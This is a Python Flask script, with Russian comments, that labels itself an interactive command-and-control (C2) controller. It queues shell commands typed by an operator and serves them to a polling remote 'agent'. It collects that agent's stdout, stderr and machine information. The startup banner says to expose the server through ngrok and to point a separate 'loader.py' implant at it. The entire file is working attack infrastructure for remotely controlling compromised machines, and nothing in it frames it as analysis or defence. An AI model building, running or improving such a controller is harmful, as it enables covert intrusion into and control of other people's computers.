import threading
import queue
import logging
import sys # <-- Добавьте этот импорт
from flask import Flask, request, jsonify

if sys.platform == 'win32':
    try:
        sys.stdout.reconfigure(encoding='utf-8')
        sys.stderr.reconfigure(encoding='utf-8')
    except Exception:
        pass


# Оставляем только критические ошибки Flask, убираем спам "GET /command 200"
logging.getLogger('werkzeug').setLevel(logging.ERROR)

app = Flask(__name__)
command_queue = queue.Queue()
result_event = threading.Event()
latest_result = None

@app.route('/command', methods=['GET'])
def get_command():
    try:
        cmd = command_queue.get_nowait()
        return jsonify({"cmd": cmd})
    except queue.Empty:
        return jsonify({"cmd": None})

@app.route('/result', methods=['POST'])
def post_result():
    global latest_result
    try:
        # force=True игнорирует заголовок Content-Type, помогает при кривых запросах
        data = request.get_json(force=True)
        if not data:
            return jsonify({"error": "Пустой JSON"}), 400
        latest_result = data
        result_event.set()
        return jsonify({"status": "ok"})
    except Exception as e:
        logging.error(f"Ошибка в /result: {e}")
        return jsonify({"error": str(e)}), 500

def cli_loop():
    print("\n[CONSOLE] Введите команду (или 'exit' для выхода):")
    while True:
        try:
            cmd = input("CMD> ").strip()
            if cmd.lower() == 'exit':
                print("[*] Завершение работы контроллера...")
                break
            if not cmd:
                continue
            
            command_queue.put(cmd)
            print(f"[*] Команда отправлена: {cmd}. Ожидание ответа...")

            if result_event.wait(timeout=30):
                result_event.clear()
                if latest_result:
                    #print(f"\n{'='*50}")
                    print(f"[{latest_result.get('timestamp', 'N/A')}] Ответ от {latest_result.get('machine_info', 'N/A')}:")
                    print(f"{'-'*50}")
                    print(latest_result.get('stdout', ''))
                    if latest_result.get('stderr'):
                        print(f"[STDERR]: {latest_result.get('stderr')}")
                    #print(f"{'='*50}\n")
                else:
                    print("[!] Пустой ответ.")
            else:
                print("[!] Таймаут ожидания ответа (30 сек). Агент не ответил.")
        except KeyboardInterrupt:
            print("\n[*] Прервано пользователем.")
            break
        except Exception as e:
            print(f"[!] Ошибка CLI: {e}")

if __name__ == "__main__":
    print(f"{'='*60}")
    print("       [***] Интерактивный контроллер (C2)  ")
    print(f"{'='*60}")
    print("Ожидание подключений на http://127.0.0.1:5000")
    print("Запустите: ngrok http 5000")
    print("⚠️ ОБЯЗАТЕЛЬНО обновите CONTROLLER_URL в loader.py!\n")
    
    cli_thread = threading.Thread(target=cli_loop, daemon=True)
    cli_thread.start()

    app.run(host="127.0.0.1", port=5000, debug=False, use_reloader=False)